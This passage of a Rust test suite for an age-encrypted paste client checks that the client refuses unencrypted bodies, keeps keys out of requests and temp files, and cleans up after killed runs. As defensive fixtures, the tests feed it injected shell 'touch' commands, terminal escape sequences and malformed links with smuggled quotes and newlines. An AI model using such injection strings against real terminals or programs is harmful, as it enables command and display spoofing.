    let link = |fake: &FakeServer| format!("{}/abcd1234#{}", fake.url(), new_key());

    // A body that is not armour is refused, whatever it holds, since the link
    // holds a key.
    let body = format!("{}\n\ntouch {}\n", payloads.join("\n"), marker(9).display());
    let fake = FakeServer::with_headers(200, &headers, body.into_bytes());
    assert_eq!(
        one_error(&user.run(&["get", &link(&fake)], b"")),
        "scrip: this link holds a key, but the paste is not encrypted"
    );
    assert_eq!(fake.hits(), 1);

    // Armour with junk after its first line: age refuses it, and the burn
    // header has it kept, byte for byte.
    let junk = format!(
        "{}{}\n\x1b]0;owned\x07\n",
        text(ARMOUR),
        payloads.join("\n")
    )
    .into_bytes();
    let fake =
        FakeServer::with_headers(200, &format!("{headers}X-Scrip-Burn: 1\r\n"), junk.clone());
    let o = user.run(&["get", &link(&fake)], b"");
    assert_eq!(o.status.code(), Some(1), "{o:?}");
    assert!(o.stdout.is_empty());
    assert!(
        o.stderr
            .iter()
            .all(|&b| b == b'\n' || (b' '..=b'~').contains(&b)),
        "{:?}",
        text(&o.stderr)
    );
    let kept = user.folder().join("kept/abcd1234.age");
    assert_eq!(std::fs::read(&kept).unwrap(), junk);
    assert_eq!(mode(&kept), 0o600);

    // An error is reported as for a paste.
    let fake = FakeServer::with_headers(
        500,
        &headers,
        b"\x1b]0;owned\x07\x1b[2J\xc2\x9b31m\x9bboom\r\nsecond line\n".to_vec(),
    );
    assert_eq!(
        one_error(&user.run(&["get", &link(&fake)], b"")),
        "scrip: the server answered 500: ]0;owned[2J31mboom"
    );

    for i in [0, 1, 2, 3, 9] {
        assert!(!marker(i).exists(), "payload {i} ran");
    }
    assert_eq!(entries(&user.folder()), ["kept"]);
    assert_eq!(entries(&user.work()), Vec::<String>::new());
}

#[tokio::test(flavor = "multi_thread")]
async fn the_key_never_reaches_a_server() {
    if skip_age("the_key_never_reaches_a_server") {
        return;
    }
    let mut user = User::new(0);
    let good = [
        "https://t.local/abcd1234".to_string(),
        "https://t.local/raw/abcd1234".to_string(),
        TOKEN.to_string(),
        far().to_string(),
    ];
    let paste = FakeServer::new(200, reply(&good));
    user.url = Some(paste.url());
    let plain = b"for the two ends only\n";
    let (url, key) = printed_link(&user.run(&["-e"], plain));
    assert_eq!(url, good[0]);
    let sent = paste.requests();
    assert_eq!(sent.len(), 1);
    let split = sent[0].windows(4).position(|w| w == b"\r\n\r\n").unwrap();
    let armour = sent[0][split + 4..].to_vec();
    assert!(armour.starts_with(ARMOUR), "{}", text(&sent[0]));

    let read = FakeServer::with_headers(200, "Content-Type: text/plain\r\n", armour);
    let link = format!("{}/abcd1234#{key}", read.url());
    let o = user.run(&["get", &link], b"");
    assert_eq!(o.stdout, plain, "{o:?}");
    let o = user.run(&["get"], format!("{link}\n").as_bytes());
    assert_eq!(o.stdout, plain, "{o:?}");

    let reads = read.requests();
    assert_eq!(reads.len(), 2);
    for req in reads.iter().chain(&sent) {
        for secret in [&b"#"[..], b"AGE-SECRET-KEY", key.as_bytes(), &plain[..10]] {
            assert!(!holds(req, secret), "{secret:?} in {}", text(req));
        }
    }
    for req in &reads {
        assert!(req.starts_with(b"GET /raw/abcd1234 HTTP/"), "{}", text(req));
    }
}

/// `scrip rm` takes its links apart with the same code as `scrip get`.
#[tokio::test(flavor = "multi_thread")]
async fn get_and_rm_refuse_a_link_off_the_pattern_before_any_request() {
    if skip("get_and_rm_refuse_a_link_off_the_pattern_before_any_request") {
        return;
    }
    let fake = FakeServer::new(200, b"asked\n".to_vec());
    let mut user = User::new(fake.port);
    let s = fake.url();
    let key = format!("AGE-SECRET-KEY-1{}", "Q".repeat(58));
    for link in [
        String::new(),
        "ABCD".into(),
        "ab-cd".into(),
        "a".repeat(27),
        "raw/abcd".into(),
        format!("{}/abcd", s.replace("http", "ftp")),
        format!("{s}/ABCD"),
        format!("{s}/"),
        s.clone(),
        s.replace("://", "://user@") + "/abcd",
        format!("{s}/it's/abcd"),
        format!("{s}/a b/abcd"),
        format!("{s}/a\"b/abcd"),
        format!("{s}/a\\b/abcd"),
        format!("{s}/a\nb/abcd"),
        format!("{s}/abcd\n"),
        s.replace("127.0.0.1", "[::1]") + "/abcd",
        s.replace("http://", "") + "/abcd",
    ] {
        for link in [link.clone(), format!("{link}#{key}")] {
            for cmd in ["get", "rm"] {
                let err = one_error(&user.run(&[cmd, &link], b""));
                assert_eq!(err, "scrip: not a paste link or slug", "{cmd} {link:?}");
            }
        }
    }
    assert_eq!(fake.hits(), 0);
    // A bare slug needs SCRIP_URL, or the server's own address.
    user.url = None;
    for cmd in ["get", "rm"] {
        let err = one_error(&user.run(&[cmd, "abcd"], b""));
        assert!(err.starts_with("scrip: set SCRIP_URL"), "{cmd}: {err}");
    }
    assert_eq!(fake.hits(), 0);
    assert!(!user.folder().exists());
}

#[tokio::test(flavor = "multi_thread")]
async fn a_run_cut_short_leaves_no_folder_behind() {
    if skip_age("a_run_cut_short_leaves_no_folder_behind") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    std::fs::create_dir_all(user.folder()).unwrap();
    std::fs::set_permissions(user.folder(), Permissions::from_mode(0o700)).unwrap();
    // The folder of a process that is alive stays.
    let alive = format!("run.{}.{}", host(), std::process::id());
    std::fs::create_dir(user.folder().join(&alive)).unwrap();
    // Starts -e and waits until age reads the paste, which does not end.
    let start = || {
        let mut run = user
            .command(Path::new(SCRIPT_PATH), &["-e"])
            .spawn()
            .unwrap();
        let stdin = run.stdin.take().unwrap();
        let folder = run_folder(&user, run.id());
        let deadline = Instant::now() + Duration::from_secs(30);
        while !folder.join("recipient").exists() {
            assert!(Instant::now() < deadline, "the run never got to age");
            std::thread::sleep(Duration::from_millis(10));
        }
        (run, stdin, folder)
    };

    // A signal that can be caught ends the run, which removes its folder.
    let (run, stdin, folder) = start();
    let kill = Command::new("sh")
        .args(["-c", &format!("kill -TERM {}", run.id())])
        .status()
        .unwrap();
    assert!(kill.success());
    drop(stdin);
    let o = finish(run);
    assert_eq!(o.status.code(), Some(1), "{o:?}");
    assert!(o.stdout.is_empty(), "{o:?}");
    assert!(!folder.exists());

    // SIGKILL leaves the folder, and the next run removes it, with any other
    // folder of this host whose process is gone. A home can be shared by
    // several hosts, and a process ID means nothing on another one, so their
    // folders stay.
    let (mut run, stdin, folder) = start();
    run.kill().unwrap();
    run.wait().unwrap();
    drop(stdin);
    assert!(folder.exists());
    let mut done = Command::new("sh").args(["-c", "exit 0"]).spawn().unwrap();
    done.wait().unwrap();
    let (h, gone) = (host(), done.id());
    let elsewhere = [format!("run.not-{h}.{gone}"), format!("run.{h}.x.{gone}")];
    for name in [&elsewhere[0], &elsewhere[1], &format!("run.{h}.{gone}")] {
        std::fs::create_dir(user.folder().join(name)).unwrap();
    }
    let mut left = vec![alive, "tokens".to_string()];
    left.extend(elsewhere);
    left.sort();
    let (url, key) = printed_link(&user.run(&["-e"], b"next\n"));
    assert!(
        !folder.exists(),
        "the folder of a run killed with SIGKILL is left"
    );
    assert_eq!(entries(&user.folder()), left);
    let o = user.run(&["get", &format!("{}#{key}", local(&url, sv.port))], b"");
    assert_eq!(o.stdout, b"next\n", "{o:?}");
    assert_eq!(entries(&user.folder()), left);
    assert_eq!(slugs(&user), [slug_of(&url)], "a run cut short pasted");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_host_name_unfit_for_a_folder_name_becomes_unknown() {
    if skip_age("a_host_name_unfit_for_a_folder_name_becomes_unknown") {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    std::fs::create_dir_all(user.folder()).unwrap();
    std::fs::set_permissions(user.folder(), Permissions::from_mode(0o700)).unwrap();
    // uname is a shim that prints the name of each case, or fails.
    let shims = user.dir.path().join("shims");
    std::fs::create_dir(&shims).unwrap();
    let mut path = OsString::from(&shims);
    path.push(":");
    path.push(&user.path);
    user.path = path;
    let long = "a".repeat(64);
    let cases = [
        ("printf '%s\\n' a/b".to_string(), "unknown"),
        ("printf '%s\\n' '*'".to_string(), "unknown"),
        (format!("printf '%s\\n' {long}a"), "unknown"),
        ("exit 1".to_string(), "unknown"),
        (format!("printf '%s\\n' {long}"), long.as_str()),
    ];
    for (uname, host) in &cases {
        let shim = shims.join("uname");
        std::fs::write(&shim, format!("#!/bin/sh\n{uname}\n")).unwrap();
        std::fs::set_permissions(&shim, Permissions::from_mode(0o755)).unwrap();
        // -e makes its folder before age waits for the end of the paste.
        let mut run = user
            .command(Path::new(SCRIPT_PATH), &["-e"])
            .spawn()
            .unwrap();
        let mut stdin = run.stdin.take().unwrap();
        let deadline = Instant::now() + Duration::from_secs(30);
        let made = loop {
            let mut names = entries(&user.folder());
            names.retain(|n| n.starts_with("run."));
            if !names.is_empty() {
                break names;
            }
            if run.try_wait().unwrap().is_some() {
                panic!("uname {uname:?}: no folder, {:?}", finish(run));
            }
            assert!(Instant::now() < deadline, "uname {uname:?}: no folder");
            std::thread::sleep(Duration::from_millis(10));
        };
        let want = format!("run.{host}.{}", run.id());
        assert_eq!(made, [want], "uname {uname:?}");
        stdin.write_all(b"odd host\n").unwrap();
        drop(stdin);
        printed_link(&finish(run));
        assert_eq!(entries(&user.folder()), ["tokens"], "uname {uname:?}");
    }
}

/// The files under `dir`, at any depth, that hold `needle`.
fn files_holding(dir: &Path, needle: &[u8]) -> Vec<PathBuf> {
    let mut found = Vec::new();
    for e in std::fs::read_dir(dir).unwrap() {
        let p = e.unwrap().path();
        if p.is_dir() && !p.is_symlink() {
            found.extend(files_holding(&p, needle));
        } else if std::fs::read(&p).is_ok_and(|b| holds(&b, needle)) {
            found.push(p);
        }
    }
    found
}

#[tokio::test(flavor = "multi_thread")]
async fn a_get_killed_while_age_writes_leaves_the_key_in_no_file() {
    if skip_age("a_get_killed_while_age_writes_leaves_the_key_in_no_file") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    // More than a pipe holds, so age waits on its output until it is read.
    let big: Vec<u8> = (0..200 * 1024).map(|i| (i % 251) as u8).collect();
    let (url, key) = printed_link(&user.run(&["-e"], &big));
    let link = format!("{}#{key}", local(&url, sv.port));
    // Some shells keep a here-document, and so the key, in a file in TMPDIR.
    let tmp = user.dir.path().join("tmp");
    std::fs::create_dir(&tmp).unwrap();
    let mut run = user
        .command(Path::new(SCRIPT_PATH), &["get"])
        .env("TMPDIR", &tmp)
        .spawn()
        .unwrap();
    let mut stdin = run.stdin.take().unwrap();
    stdin.write_all(format!("{link}\n").as_bytes()).unwrap();
    drop(stdin);
    let mut out = run.stdout.take().unwrap();
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        let mut first = [0u8; 1];
        let wrote = out.read_exact(&mut first).is_ok();
        let _ = tx.send((wrote, out));
    });
    let started = rx.recv_timeout(Duration::from_secs(30));
    run.kill().unwrap();
    run.wait().unwrap();
    let (wrote, out) = started.expect("age never wrote the paste");
    assert!(wrote, "the run ended before age wrote the paste");
    // Without a reader, age stops.
    drop(out);
    let folder = run_folder(&user, run.id());
    assert!(folder.exists());
    assert!(entries(&tmp).is_empty(), "{:?}", entries(&tmp));

    let o = user.run(&["get", &link], b"");
    assert!(o.stdout == big, "{}", text(&o.stderr));
    assert!(
        !folder.exists(),
        "the folder of a run killed with SIGKILL is left"
    );
    assert_eq!(entries(&user.folder()), ["tokens"]);
    let found = files_holding(user.dir.path(), key.as_bytes());
    assert!(found.is_empty(), "the key is in {found:?}");
}

#[tokio::test(flavor = "multi_thread")]
async fn every_run_that_opens_the_state_folder_sets_tmpdir_in_its_run_folder() {
    if skip("every_run_that_opens_the_state_folder_sets_tmpdir_in_its_run_folder") {
        return;
    }
    let sv = server().await;
    for shell in shells() {
        let mut user = User::new(sv.port);
        // In the environment, so that it stays exported when the script
        // points TMPDIR into its run folder.
        let tmp = user.dir.path().join("tmp");
        std::fs::create_dir(&tmp).unwrap();
        let log = user.dir.path().join("tmpdir.log");
        let shims = user.dir.path().join("shims");
        std::fs::create_dir(&shims).unwrap();
        let real = which("curl", &user.path).expect("curl on the PATH");
        let shim = shims.join("curl");
        std::fs::write(
            &shim,
            format!(
                "#!/bin/sh\nprintf '%s\\n' \"$TMPDIR\" >>'{}'\nexec '{}' \"$@\"\n",
                log.display(),
                real.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&shim, Permissions::from_mode(0o755)).unwrap();
        let mut path = OsString::from(&shims);
        path.push(":");
        path.push(&user.path);
        user.path = path;

        let run = |args: &[&str], input: &[u8]| -> (u32, Output) {
            let mut cmd = user.shell_command(shell, Path::new(SCRIPT_PATH), args);
            cmd.env("TMPDIR", &tmp);
            let mut child = cmd.spawn().unwrap();
            let pid = child.id();
            let _ = child.stdin.take().unwrap().write_all(input);
            (pid, finish(child))
        };
        let mut curls = 0;
        let mut check = |pid: u32, what: &str| {
            curls += 1;
            let want = user.folder().join(format!("run.{}.{}", host(), pid));
            let logged = std::fs::read_to_string(&log).unwrap();
            let seen: Vec<&str> = logged.lines().collect();
            assert_eq!(
                seen.len(),
                curls,
                "{shell} {what}: curl ran {} times: {logged:?}",
                seen.len()
            );
            assert_eq!(
                seen.last().copied(),
                Some(want.to_str().unwrap()),
                "{shell} {what}: {logged:?}"
            );
            let left = entries(&user.folder());
            assert!(
                left.iter().all(|n| !n.starts_with("run.")),
                "{shell} {what}: {left:?}"
            );
            assert!(
                entries(&tmp).is_empty(),
                "{shell} {what}: TMPDIR has {:?}",
                entries(&tmp)
            );
        };

        let (pid, o) = run(&[], b"one\n");
        let first = printed_url(&o);
        check(pid, "plain paste");

        let (pid, o) = run(&["-b", "-t", "1h"], b"two\n");
        let second = printed_url(&o);
        check(pid, "paste with -b -t 1h");

        let link = local(&first, sv.port);
        let (pid, o) = run(&["rm", &link], b"");
        assert!(o.status.success(), "{shell} rm: {o:?}");
        check(pid, "rm");
        assert_eq!(slugs(&user), [slug_of(&second)], "{shell}");
    }
}

/// A token left in TMPDIR by a SIGKILL under oksh stays in that run's folder
/// in the state folder, and the next run removes the folder.
#[tokio::test(flavor = "multi_thread")]
async fn a_paste_killed_with_sigkill_under_oksh_leaves_no_token_outside_the_state_folder() {
    if skip_for(
        "a_paste_killed_with_sigkill_under_oksh_leaves_no_token_outside_the_state_folder",
        missing_tool().or_else(|| missing(&[("oksh", &["-c", "exit 0"])])),
    ) {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    // oksh keeps a here-document in a file in TMPDIR. save keeps this line,
    // so the here-document that rewrites the token file holds TOKEN.
    let seeded = format!("old {TOKEN} {}\n", now() + 3600);
    user.seed(&seeded);
    let tmp = user.dir.path().join("tmp");
    std::fs::create_dir(&tmp).unwrap();
    // A cat shim stops when its output is a regular file, as save rewrites
    // the token file, and records its pid. Otherwise it runs the real cat.
    let pid_file = user.dir.path().join("cat.pid");
    let shims = user.dir.path().join("shims");
    std::fs::create_dir(&shims).unwrap();
    let real = which("cat", &user.path).expect("cat on the PATH");
    let shim = shims.join("cat");
    std::fs::write(
        &shim,
        format!(
            "#!/bin/sh\nif [ -f /dev/stdout ]; then\n  printf '%s\\n' \"$$\" >'{}'\n  exec sleep 60\nfi\nexec '{}' \"$@\"\n",
            pid_file.display(),
            real.display()
        ),
    )
    .unwrap();
    std::fs::set_permissions(&shim, Permissions::from_mode(0o755)).unwrap();
    let mut path = OsString::from(&shims);
    path.push(":");
    path.push(&user.path);
    user.path = path;

    let mut cmd = user.shell_command("oksh", Path::new(SCRIPT_PATH), &[]);
    cmd.env("TMPDIR", &tmp);
    let mut run = cmd.spawn().unwrap();
    let run_pid = run.id();
    let _ = run.stdin.take().unwrap().write_all(b"plain\n");

    let deadline = Instant::now() + Duration::from_secs(30);
    let mut cat_pid = None;
    loop {
        if let Ok(s) = std::fs::read_to_string(&pid_file) {
            if let Ok(pid) = s.trim().parse::<u32>() {
                cat_pid = Some(pid);
                break;
            }
        }
        if run.try_wait().unwrap().is_some() || Instant::now() >= deadline {
            break;
        }
        std::thread::sleep(Duration::from_millis(10));
    }
    let _ = run.kill();
    let _ = run.wait();
    if let Some(pid) = cat_pid {
        let killed = Command::new("sh")
            .args(["-c", &format!("kill -KILL {pid}")])
            .status()
            .unwrap();
        assert!(killed.success(), "could not kill the cat shim");
    }
    assert!(cat_pid.is_some(), "the cat shim never started");

    let run_dir = run_folder(&user, run_pid);
    let tmp_files = entries(&tmp);
    let tmp_tokens = files_holding(&tmp, TOKEN.as_bytes());
    assert!(
        tmp_files.is_empty() && tmp_tokens.is_empty(),
        "TMPDIR has {tmp_files:?}, with TOKEN in {tmp_tokens:?}"
    );
    let found = files_holding(user.dir.path(), TOKEN.as_bytes());
    assert!(
        found.contains(&user.tokens()),
        "TOKEN is not in {}: {found:?}",
        user.tokens().display()
    );
    assert!(
        found.iter().any(|p| p.starts_with(&run_dir)),
        "TOKEN is not under {}: {found:?}",
        run_dir.display()
    );
    assert_eq!(
        found.len(),
        2,
        "TOKEN is in files other than tokens and run.<pid>: {found:?}"
    );

    // The script's message says to remove the lock. The shim has done its
    // work, so the next plain paste runs the real cat, removes the dead run's
    // folder and leaves TOKEN only in tokens.
    std::fs::remove_file(&shim).unwrap();
    let lock = user.folder().join("lock");
    assert!(lock.exists(), "the killed run left no lock");
    std::fs::remove_dir_all(&lock).unwrap();
    let o = user.run(&[], b"after\n");
    printed_url(&o);
    assert!(!run_dir.exists(), "run.<pid> was left behind");
    assert_eq!(
        files_holding(user.dir.path(), TOKEN.as_bytes()),
        vec![user.tokens()],
        "TOKEN is in other files after the next paste"
    );
}

/// Runs `get` with `link` on standard input, reads one byte of the paste and
/// closes the pipe, as `scrip get | head -c 1` does.
fn read_one_byte(user: &User, link: &str) -> Output {
    let input = format!("{link}\n");
    let mut run = user.spawn(Path::new(SCRIPT_PATH), &["get"], input.as_bytes());
    let mut out = run.stdout.take().unwrap();
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        let wrote = out.read_exact(&mut [0u8; 1]).is_ok();
        drop(out);
        let _ = tx.send(wrote);
    });
    let wrote = rx.recv_timeout(Duration::from_secs(30));
    let o = finish(run);
    assert_eq!(wrote, Ok(true), "no byte of the paste came: {o:?}");
    o
}

#[tokio::test(flavor = "multi_thread")]
async fn a_reader_that_stops_early_gets_no_decryption_error() {
    if skip_age("a_reader_that_stops_early_gets_no_decryption_error") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    // More than a pipe holds, so age still has to write when the reader stops.
    let big: Vec<u8> = (0..200 * 1024).map(|i| (i % 251) as u8).collect();

    // SIGPIPE stops age, and scrip ends with age's status and says nothing,
    // as cat does with a plain paste.
    let (url, key) = printed_link(&user.run(&["-e"], &big));
    let o = read_one_byte(&user, &format!("{}#{key}", local(&url, sv.port)));
    assert_eq!(o.status.code(), Some(141), "{o:?}");
    assert!(o.stderr.is_empty(), "{}", text(&o.stderr));
    assert_eq!(entries(&user.folder()), ["tokens"]);

    // The reader did not see all of a burn paste, so its armour is kept.
    let (url, key) = printed_link(&user.run(&["-e", "-b"], &big));
    let slug = slug_of(&url);
    let o = read_one_byte(&user, &format!("{}#{key}", local(&url, sv.port)));
    assert_eq!(o.status.code(), Some(141), "{o:?}");
    let kept = user.folder().join("kept").join(format!("{slug}.age"));
    assert_eq!(
        text(&o.stderr),
        format!(
            "scrip: the server no longer has this paste, so its armour is kept in {}\n",
            kept.display()
        )
    );
    assert_eq!(raw(sv.port, &slug).0, 404, "the server still has it");
    assert_eq!(mode(&kept), 0o600);
    let d = age_decrypt(&std::fs::read(&kept).unwrap(), &key);
    assert!(d.status.success() && d.stdout == big, "{}", text(&d.stderr));
    assert_eq!(entries(&user.folder()), ["kept", "tokens"]);
}

#[test]
fn get_reads_no_paste_over_64_mib() {
    if skip("get_reads_no_paste_over_64_mib") {
        return;
    }
    let user = User::new(0);
    // A server that says how much it sends is refused before the body.
    let fake = FakeServer::verbatim(
        format!(
            "HTTP/1.1 200 Fake\r\nContent-Length: {}\r\nConnection: close\r\n\r\nxyz",
            (64 << 20) + 1
        )
        .into_bytes(),
    );
    let o = user.run(&["get", &format!("{}/abcd1234", fake.url())], b"");
    assert_eq!(o.status.code(), Some(1), "{o:?}");
    assert!(o.stdout.is_empty(), "{o:?}");
    let err = text(&o.stderr);
    let lines: Vec<&str> = err.lines().collect();
    assert_eq!(lines.len(), 2, "{err:?}");
    assert!(lines[0].starts_with("curl: (63) "), "{err:?}");
    assert_eq!(
        lines[1],
        format!("scrip: the request to {} failed", fake.url())
    );
    assert_eq!(fake.hits(), 1);
    assert_eq!(entries(&user.folder()), Vec::<String>::new());
}

/// A new key from age-keygen in the file `name` under `dir`, and its public
/// key.
fn age_key_file(dir: &Path, name: &str) -> (String, String) {
    let file = dir.join(name);
    let made = Command::new("age-keygen")
        .arg("-o")
        .arg(&file)
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert!(made.status.success(), "{made:?}");
    let o = Command::new("age-keygen")
        .arg("-y")
        .arg(&file)
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert!(o.status.success(), "{o:?}");
    let public = text(&o.stdout).trim_end().to_string();
    assert!(public.starts_with("age1"), "{public:?}");
    (file.to_str().unwrap().to_string(), public)
}

/// A new ssh key of type `kind`, without a passphrase, in the file `path`,
/// and its public key, the line of `path.pub`.
fn ssh_key(path: &Path, kind: &str) -> String {
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    let o = Command::new("ssh-keygen")
        .args(["-q", "-t", kind, "-N", "", "-C", "scrip test key", "-f"])
        .arg(path)
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert!(o.status.success(), "{o:?}");
    let public = std::fs::read_to_string(format!("{}.pub", path.display())).unwrap();
    public.trim_end().to_string()
}

/// A passphrase for one test, made at run time.
fn passphrase() -> String {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .subsec_nanos();
    format!("horse battery {nanos} staple")
}

/// A word for the shell, in single quotes.
fn quoted(word: &str) -> String {
    format!("'{}'", word.replace('\'', r"'\''"))
}

/// Runs the shell command `line` in a pseudo-terminal that `script` of
/// util-linux opens, in the environment of a run of the script, and types
/// `typed` there. Returns how it ended and what the terminal showed.
fn terminal(user: &User, line: &str, typed: &str) -> (std::process::ExitStatus, String) {
    let mut cmd = Command::new("script");
    cmd.args(["-qec", line, "/dev/null"]);
    user.setup(&mut cmd);
    // script runs `line` with SHELL.
    cmd.env("SHELL", which("sh", &user.path).unwrap());
    let mut child = cmd.spawn().unwrap();
    let _ = child.stdin.take().unwrap().write_all(typed.as_bytes());
    let o = finish(child);
    (o.status, text(&o.stdout))
}

/// Runs the script with `args` in a terminal and types `typed` there, as
/// `terminal` does. Its standard input is that terminal, or a pipe that
/// `input` comes through. Returns what the script printed on stdout and
/// stderr, which go to files, and what the terminal showed.
fn in_terminal(user: &User, args: &[&str], input: Option<&[u8]>, typed: &str) -> (Output, String) {
    static RUNS: AtomicUsize = AtomicUsize::new(0);
    let n = RUNS.fetch_add(1, Ordering::SeqCst);
    let file = |what: &str| user.dir.path().join(format!("tty-{n}.{what}"));
    let mut line = format!("sh {}", quoted(SCRIPT_PATH));
    for arg in args {
        line = format!("{line} {}", quoted(arg));
    }
    if let Some(bytes) = input {
        std::fs::write(file("in"), bytes).unwrap();
        line = format!("cat {} | {line}", quoted(file("in").to_str().unwrap()));
    }
    let (out, err) = (file("out"), file("err"));
    line = format!(
        "{line} >{} 2>{}",
        quoted(out.to_str().unwrap()),
        quoted(err.to_str().unwrap())
    );
    let (status, shown) = terminal(user, &line, typed);
    let o = Output {
        status,
        stdout: std::fs::read(&out).unwrap_or_default(),
        stderr: std::fs::read(&err).unwrap_or_default(),
    };
    (o, shown)
}

/// Runs the script with `args` under `setsid -w` of util-linux, so without a
/// terminal, with `input` on a pipe.
fn without_terminal(user: &User, args: &[&str], input: &[u8]) -> Output {
    let mut cmd = Command::new("setsid");
    cmd.args(["-w", "sh", SCRIPT_PATH]).args(args);
    user.setup(&mut cmd);
    let mut child = cmd.spawn().unwrap();
    let _ = child.stdin.take().unwrap().write_all(input);
    finish(child)
}

/// Asserts that every line on stderr of `o` is a warning of age.
fn only_warnings(o: &Output) {
    let err = text(&o.stderr);
    assert!(
        err.lines().all(|l| l.starts_with("age: warning: ")),
        "stderr {err:?}"
    );
}

/// The link that -r or -p printed, which has no # part and has to be all the
/// run printed on stdout. Whatever age said about the keys is on stderr, and
/// it can only be warnings.
fn printed_plain_link(o: &Output) -> String {
    assert!(
        o.status.success(),
        "{:?}, stderr {:?}",
        o.status,
        text(&o.stderr)
    );
    only_warnings(o);
    let out = text(&o.stdout);
    let url = out
        .strip_suffix('\n')
        .unwrap_or_else(|| panic!("no newline after the link: {out:?}"));
    assert!(!url.contains('\n') && !url.contains('#'), "{out:?}");
    assert!(url.starts_with("https://t.local/"), "{url:?}");
    url.to_string()
}

/// Asserts that `o`, a run of get, ended well and printed `plain`.
fn read_back(o: &Output, plain: &[u8], what: &str) {
    assert!(
        o.status.success(),
        "{what}: {:?}, stderr {:?}",
        o.status,
        text(&o.stderr)
    );
    only_warnings(o);
    assert!(o.stdout == plain, "{what}: stdout {:?}", text(&o.stdout));
}

/// The error line of a run of get that failed on a burn paste, and the
/// armour that it kept in kept/SLUG.age. The run printed nothing.
fn kept_after(o: &Output, user: &User, slug: &str) -> (String, Vec<u8>) {
    assert_eq!(o.status.code(), Some(1), "stderr {:?}", text(&o.stderr));
    assert!(o.stdout.is_empty(), "stdout {:?}", text(&o.stdout));
    let kept = user.folder().join(format!("kept/{slug}.age"));
    let err = text(&o.stderr);
    let lines: Vec<&str> = err.lines().collect();
    assert_eq!(lines.len(), 2, "{err:?}");
    assert_eq!(
        lines[1],
        format!(
            "scrip: the server no longer has this paste, so its armour is kept in {}",
            kept.display()
        )
    );
    assert_eq!(mode(&kept), 0o600);
    (lines[0].to_string(), std::fs::read(&kept).unwrap())
}

/// Asserts that no command line in the shim log `log` holds any of
/// `secrets`.
fn no_secret_in(log: &Path, secrets: &[&str]) {
    let argv = std::fs::read_to_string(log).unwrap();
    for secret in secrets {
        assert!(
            !argv.contains(secret),
            "{secret} on a command line:\n{argv}"
        );
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn r_encrypts_to_age_keys_and_get_reads_them_with_i() {
    if skip_age("r_encrypts_to_age_keys_and_get_reads_them_with_i") {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    let log = user.log_command_lines();
    let keys = user.dir.path().join("keys");
    std::fs::create_dir(&keys).unwrap();
    let (one, one_pub) = age_key_file(&keys, "one");
    let (two, two_pub) = age_key_file(&keys, "two");
    let words = b"fn main() {}\nand no newline at the end".to_vec();
    let bytes: Vec<u8> = (0..=255).collect();
    let file = user.file("main.rs", &words);
    let get = |key: &str, link: &str| user.run(&["get", "-i", key, link], b"");

    // One key, with the paste in a file and on standard input. Nothing in
    // the link is secret, so it has no # part.
    let cases: [(&[&str], &[u8], &[u8]); 2] = [
        (&["-r", &one_pub, &file], b"", &words),
        (&["-r", &one_pub], &bytes, &bytes),
    ];
    for (args, input, plain) in cases {
        let url = printed_plain_link(&user.run(args, input));
        let (st, armour) = raw(sv.port, &slug_of(&url));
        assert_eq!(st, 200, "{args:?}");
        assert!(armour.starts_with(ARMOUR), "{args:?}: {}", text(&armour));
        assert!(!holds(&armour, &plain[..12]), "{args:?}: plaintext");
        assert_eq!(entries(&user.folder()), ["tokens"], "{args:?}");
        read_back(&get(&one, &local(&url, sv.port)), plain, "the key of -r");
        assert_eq!(entries(&user.folder()), ["tokens"], "{args:?}");
    }

    // Two keys, and each reads the paste, with the link as argument or on
    // standard input.
    let url = printed_plain_link(&user.run(&["-r", &one_pub, "-r", &two_pub, &file], b""));
    let link = local(&url, sv.port);
    for key in [&one, &two] {
        read_back(&get(key, &link), &words, key);
        let o = user.run(&["get", "-i", key], format!("{link}\n").as_bytes());
        read_back(&o, &words, key);
    }

    // A key in the link and -i together: age gets all of them, and one that
    // fits is enough.
    let (_, other) = printed_link(&user.run(&["-e"], b"another paste\n"));
    let o = get(&two, &format!("{link}#{other}"));
    read_back(&o, &words, "a key in the link that does not fit");
    let (url, key) = printed_link(&user.run(&["-e", &file], b""));
    let o = get(&one, &format!("{}#{key}", local(&url, sv.port)));
    read_back(&o, &words, "a key file that does not fit");

    // A file of keys whose last line has no line break, with a key after
    // it, and key files whose names start with -. age reads -i - from
    // standard input, so scrip hands it ./- instead.
    user.file("-keys", one_pub.as_bytes());
    std::fs::copy(&one, user.work().join("-one")).unwrap();
    std::fs::copy(&two, user.work().join("-")).unwrap();
    let url = printed_plain_link(&user.run(&["-r", "-keys", "-r", &two_pub, &file], b""));
    let link = local(&url, sv.port);
    read_back(&get("-one", &link), &words, "a name that starts with -");
    read_back(&get("-", &link), &words, "a file named -");

    // -r /dev/stdin reads the keys that come on standard input, also after
    // a file of -r, when the paste is in a file. A paste on standard input
    // goes to age as the keys, and age refuses it.
    let one_keys = user.file("one.keys", format!("{one_pub}\n").as_bytes());
    let both = format!("{one_pub}\n{two_pub}\n");
    let cases: [(&[&str], &str); 2] = [
        (&["-r", "/dev/stdin", &file], &both),
        (&["-r", &one_keys, "-r", "/dev/stdin", &file], &two_pub),
    ];
    for (args, input) in cases {
        let url = printed_plain_link(&user.run(args, input.as_bytes()));
        let link = local(&url, sv.port);
        for key in [&one, &two] {
            read_back(&get(key, &link), &words, &format!("{args:?} and {key}"));
        }
    }
    let o = user.run(&["-r", "/dev/stdin"], &words);
    assert_eq!(o.status.code(), Some(1), "{o:?}");
    assert!(o.stdout.is_empty(), "{o:?}");
    let err = text(&o.stderr);
    assert!(
        err.ends_with("scrip: age could not encrypt the paste, so nothing was pasted\n"),
        "{err:?}"
    );

    // With standard input closed, -r /dev/stdin cannot read, and the run
